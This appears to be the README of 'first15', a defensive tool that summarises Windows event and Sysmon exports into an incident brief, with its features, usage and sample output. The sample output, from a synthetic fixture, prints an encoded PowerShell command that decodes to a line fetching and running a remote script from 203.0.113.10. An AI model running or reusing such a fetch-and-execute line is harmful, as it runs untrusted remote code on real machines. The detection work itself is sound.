# first15

[![CI](https://github.com/kayal-cyber/first15/actions/workflows/ci.yml/badge.svg)](https://github.com/kayal-cyber/first15/actions/workflows/ci.yml)
[![Python 3.11+](https://img.shields.io/badge/python-3.11%2B-blue)](https://www.python.org/)
[![License: MIT](https://img.shields.io/badge/license-MIT-blue)](LICENSE)
[![Made by KAYAL](https://img.shields.io/badge/made%20by-KAYAL-0b7285)](https://github.com/kayal-cyber)
[![GitHub stars](https://img.shields.io/github/stars/kayal-cyber/first15?style=social)](https://github.com/kayal-cyber/first15)

> Windows Security/System and Sysmon exports in, plain-English incident brief
> out: logons, privilege changes, processes, persistence, and tamper signals,
> each claim backed by its evidence events.

`first15` reads export files you already hold (event logs from a host under
investigation, a purple-team debrief, or a lab) and writes the brief you would
want in the first 15 minutes: which account finally logged on after a run of
failures, what spawned what, which persistence landed within the hour, and
what the evidence cannot tell you. It makes no network calls and has no
targets. Author: kayal-cyber.

## Why another tool?

Hayabusa and Chainsaw are Sigma engines: strong, but you bring the rules and
do the reading. Velociraptor is a full platform you run on endpoints.
`first15` assumes you have a folder of exports and no questions formed yet,
so it applies a fixed, readable set of checks, prints the evidence under
every claim, and says plainly when a section is empty because the input is
missing rather than clean.

## Features

- Logon story from 4624/4625: a success after a run of failures for the same
  account and source, per-account failure bursts, and password spraying
  (many accounts from one source, each under the burst threshold). Bursts
  and sprays must fit inside `--window-hours`; failures spread over months
  do not count.
- Kerberos, privilege and credential signals: RC4 tickets (4768/4769, type
  0x17), failed pre-authentications (4771) in a burst, then a TGT or alone,
  special-privilege logons (4672), and explicit-credential logons (4648).
  A lone 4672, and a 4648 where subject and target are the same account,
  are listed at INFO with no points: they are the normal record of admin
  and service logons, and 4672 is raised when that account just had a
  failure burst followed by a success.
- Account changes: accounts created (4720) and members added to groups
  (4728/4732/4756), rated HIGH for Administrators and domain-level admin
  groups, including domain-prefixed spellings such as `TESTLAB\Domain Admins`.
- Persistence: services installed (7045 in System, binary in its
  `ImagePath`, and 4697 in Security, merged into one finding when they
  describe the same install on the same host), scheduled tasks created
  (4698, task content shown), Run/RunOnce/RunOnceEx value sets (Sysmon 13)
  and Run-key creations with no matching value set (Sysmon 12), and WMI
  event filters, consumers and bindings (Sysmon 19-21).
- Process activity from Sysmon 1 and Security 4688: top parent-to-child
  pairs, Office products spawning script interpreters or shells, browsers
  spawning shells, processes running from user-writable paths (Temp,
  AppData, Downloads, Desktop, Public, ProgramData), and PowerShell run
  with `-EncodedCommand` or a short form, with the decoded text printed.
  If 4688 events carry no `CommandLine` (the audit setting that supplies
  it is off), the brief says so instead of treating them as command-less.
- Process injection and credential access, kept narrow: Sysmon 10 opens
  of lsass.exe with VM read/write rights by a non-system source, Sysmon 8
  remote threads into sensitive targets or from writable paths, and
  Sysmon 7 loads of unsigned DLLs from writable paths.
- Network, files and DNS from Sysmon 3, 11 and 22: script interpreters and
  LOLBins connecting to external addresses, executable or script files
  created (higher in writable paths), and long or high-entropy DNS labels.
- Lateral movement: successful network logons (4624, type 3/10, or untyped
  where the export omits the type) by one account on 3 or more hosts, or
  from one source to 3 or more hosts or accounts, inside `--window-hours`.
  Hosts and accounts are listed as evidence. Interactive (type 2) logons
  do not count, and a logon with no host name cannot count towards a host
  total. `--lateral-threshold` tunes the count.
- Tampering: event logs cleared (1102 for the Security audit log, 104 for
  the System log), rated HIGH. Gaps in the record are also checked per host
  and channel: `EventRecordID` holes in an otherwise dense export are
  scored MEDIUM with the surrounding records as evidence (a sparse,
  filtered export is caveated instead of scored, because filtering leaves
  the same holes), and silences longer than `--gap-minutes` (default 30)
  and ten times the group's typical event spacing are listed at LOW.
  `--gap-minutes 0` turns both gap checks off.
- Malformed items are excluded and counted before analysis. They never
  become findings. A missing account never correlates two events, and a
  burst-then-success also needs a real source address on both sides: an
  absent address and the local-logon marker `-` do not count as one.
  Records exported twice are de-duplicated by
  `EventRecordID` + Computer + Channel when a record ID is present, and
  the excluded count is printed.
- A score that is a triage aid only: every point is itemised with its
  severity, code and reason. Caveats state what the input cannot support.

## Installation

With [pipx](https://pipx.pypa.io/) (recommended for CLI tools):

```bash
pipx install git+https://github.com/kayal-cyber/first15
```

Or from a clone:

```bash
git clone https://github.com/kayal-cyber/first15
cd first15
pip install .
```

Reading binary `.evtx` files directly is optional:

```bash
pip install "first15[evtx]"
```

Without that extra, export events to JSON or XML first, for example with
`wevtutil epl` plus an XML export, or the event export built into your
collector. The supported inputs are JSONL/`ndjson` or a JSON array of flat
event objects, Windows Event XML, flat CSV with headers such as
`Timestamp,EventID,Channel,Computer,TargetUserName,LogonType,IpAddress`
(comma-separated; `;` and tab re-exports are detected from the header),
and `.evtx` with the extra installed. UTF-8 and UTF-16 exports are both
accepted. Passing a directory scans it non-recursively for supported files
only; an unreadable `.evtx` found that way is skipped and counted as
malformed, while naming one directly is an error. Exporter field
spellings (`Event ID`, `EventID`, `event_id` and the like) are
normalised, and missing fields are tolerated rather than guessed.

## Usage

```bash
# Human-readable brief (default)
first15 export.jsonl

# A folder of exports, one brief
first15 security.jsonl sysmon.jsonl

first15 exports/

# Markdown for a ticket or report, JSON for scripts
first15 --format markdown security.jsonl
first15 --json security.jsonl

# Write to a file instead of stdout
first15 -o brief.md --format markdown security.jsonl

# Tune the logon checks
first15 --burst-threshold 10 --spray-threshold 10 --window-hours 24 security.jsonl

# Tune gap and lateral-movement checks
first15 --gap-minutes 60 --lateral-threshold 4 security.jsonl

first15 --help     # full option list
first15 --version
```

Output goes to stdout (or the `-o` file), so piping stays clean. Exit
codes: `0` when there is no finding at LOW or above, `1` when there is at
least one finding at LOW or above, `2` on usage or input errors (missing
file, no parseable events).

## Example output

Run on `tests/fixtures/readme.jsonl` (10 failed logons, one success, an
Office-spawned encoded PowerShell and a service installed from a writable
path). The exit code is 1 because findings are present.

```text
first15 incident brief (v0.1.0)
============================================================
Files: tests\fixtures\readme.jsonl
Events parsed: 13  Malformed items excluded: 0
Hosts: WS-TEST01
Window: 2025-06-15T09:00:00+00:00 -> 2025-06-15T09:18:00+00:00
Channels: Microsoft-Windows-Sysmon/Operational=1, Security=11, System=1

Score: 40 points (triage aid only, itemised below)
  +10 [HIGH] BURST_THEN_SUCCESS: 10 failed logons, then a success, for a.lopez
  +10 [HIGH] ENCODED_POWERSHELL: PowerShell run with an encoded command
  +10 [HIGH] OFFICE_SPAWNED_SCRIPT: winword.exe spawned powershell.exe (1 time(s))
  +10 [HIGH] SERVICE_CREATED: Service installed: UpdateSvc

Logon picture (4624/4625 by account and source):
  a.lopez                  from 203.0.113.10       success=1 failure=10 LogonType=3

LOGONS
------
[HIGH] BURST_THEN_SUCCESS - 10 failed logons, then a success, for a.lopez (10 pts)
  Why it matters: A long run of failures immediately before a successful logon for the same account and source is the classic brute-force / password-spray outcome. The success needs to be explained or treated as a compromise until cleared.
  Evidence:
    - 2025-06-15T09:00:00+00:00 [4625] on WS-TEST01 first failure for a.lopez LogonType=3
    - 2025-06-15T09:09:00+00:00 [4625] on WS-TEST01 last of 10 failures before the success
    - 2025-06-15T09:12:00+00:00 [4624] on WS-TEST01 SUCCESS user=a.lopez source=203.0.113.10 LogonType=3
  Check / fix: Confirm with the account owner whether this logon was theirs. If not, disable or force-reset the account, review 4672/4648 and process events for the session, and check whether the source appears against other accounts.

ACCOUNTS & PRIVILEGE
--------------------
  No findings in this section for the parsed input.

PROCESS ACTIVITY
----------------
[HIGH] ENCODED_POWERSHELL - PowerShell run with an encoded command (10 pts)
  Why it matters: An encoded PowerShell command hides the payload from plain log review. Legitimate admin scripts use it too, which is why the decoded text is printed here: judge the decoded content, not the flag.
  Evidence:
    - 2025-06-15T09:15:10+00:00 [1] on WS-TEST01 image=C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe (1 occurrence(s))
    -   command: powershell.exe -EncodedCommand SQBFAFgAIAAoAEkAVwBSACAAaAB0AHQAcAA6AC8ALwAyADAAMwAuADAALgAxADEAMwAuADEAMAAvAHAALgBwAHMAMQApAA==
    -   decoded (UTF-16LE): IEX (IWR http://203.0.113.10/p.ps1)
  Check / fix: Review the decoded command, identify who/what launched it (see parent process), and block the decoded indicators if malicious.

[HIGH] OFFICE_SPAWNED_SCRIPT - winword.exe spawned powershell.exe (1 time(s)) (10 pts)
  Why it matters: Office applications do not normally launch script interpreters or shells. A document process spawning PowerShell/cmd/mshta is the standard macro/dropper shape; check the document that was open at that time.
  Evidence:
    - 2025-06-15T09:15:10+00:00 [1] on WS-TEST01 parent=C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE child=C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
    -   command: powershell.exe -EncodedCommand SQBFAFgAIAAoAEkAVwBSACAAaAB0AHQAcAA6AC8ALwAyADAAMwAuADAALgAxADEAMwAuADEAMAAvAHAALgBwAHMAMQApAA==
  Check / fix: Identify the document or download tied to the first spawn, isolate the host if unexplained, and capture the child command line for the report.

PERSISTENCE
-----------
[HIGH] SERVICE_CREATED - Service installed: UpdateSvc (10 pts)
  Why it matters: A new service is persistence that survives reboot and usually runs as SYSTEM. The service path is a writable directory or a scripting/interpreter host, which is not how vendor services are normally installed. Events 7045 describe the same install and are shown as one finding.
  Evidence:
    - 2025-06-15T09:18:00+00:00 [7045] on WS-TEST01 service=UpdateSvc file=C:\Users\Public\update.exe
  Check / fix: Stop and disable the service if unrecognised, capture the binary for hashing, and check what it wrote or connected to.

HARDENING & TAMPERING
---------------------
  No findings in this section for the parsed input.

NETWORK, FILES & DNS
--------------------
  No findings in this section for the parsed input.

PROCESS PAIRS (top parent -> child)
------------------------------------
     1  C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE -> C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe  (Sysmon 1)

NETWORK (Sysmon 3 destinations)
--------------------------------
  No Sysmon 3 events in the input.

DNS (Sysmon 22 most queried)
----------------------------
  No Sysmon 22 events in the input.

CAVEATS
-------
  - 13 of 13 event(s) carry no EventRecordID: record-number gap checks cannot run on those events, and missing numbers were not guessed. Time-gap checks still apply where timestamps parse.
```

## Development

```bash
pip install -e ".[dev]"
ruff check .
python -m pytest -q
```

Tests are offline and use synthetic fixtures only.

## Legal & ethical use

`first15` reads export files you already hold and makes no network calls.
If you are examining someone else's host, get permission in writing first
and keep the export, its storage and its sharing inside that permission.

## Disclaimer

Provided as is, without warranty of any kind. Use it only for authorized
security testing and education on systems you own or have permission to
examine. The author takes no responsibility for misuse or damage caused by
running it. You are responsible for having permission and for complying
with applicable law.

## License

MIT — see [LICENSE](LICENSE).

---

If first15 helped you, please give it a star on GitHub to support the project: https://github.com/kayal-cyber/first15

Made by [KAYAL](https://github.com/kayal-cyber)
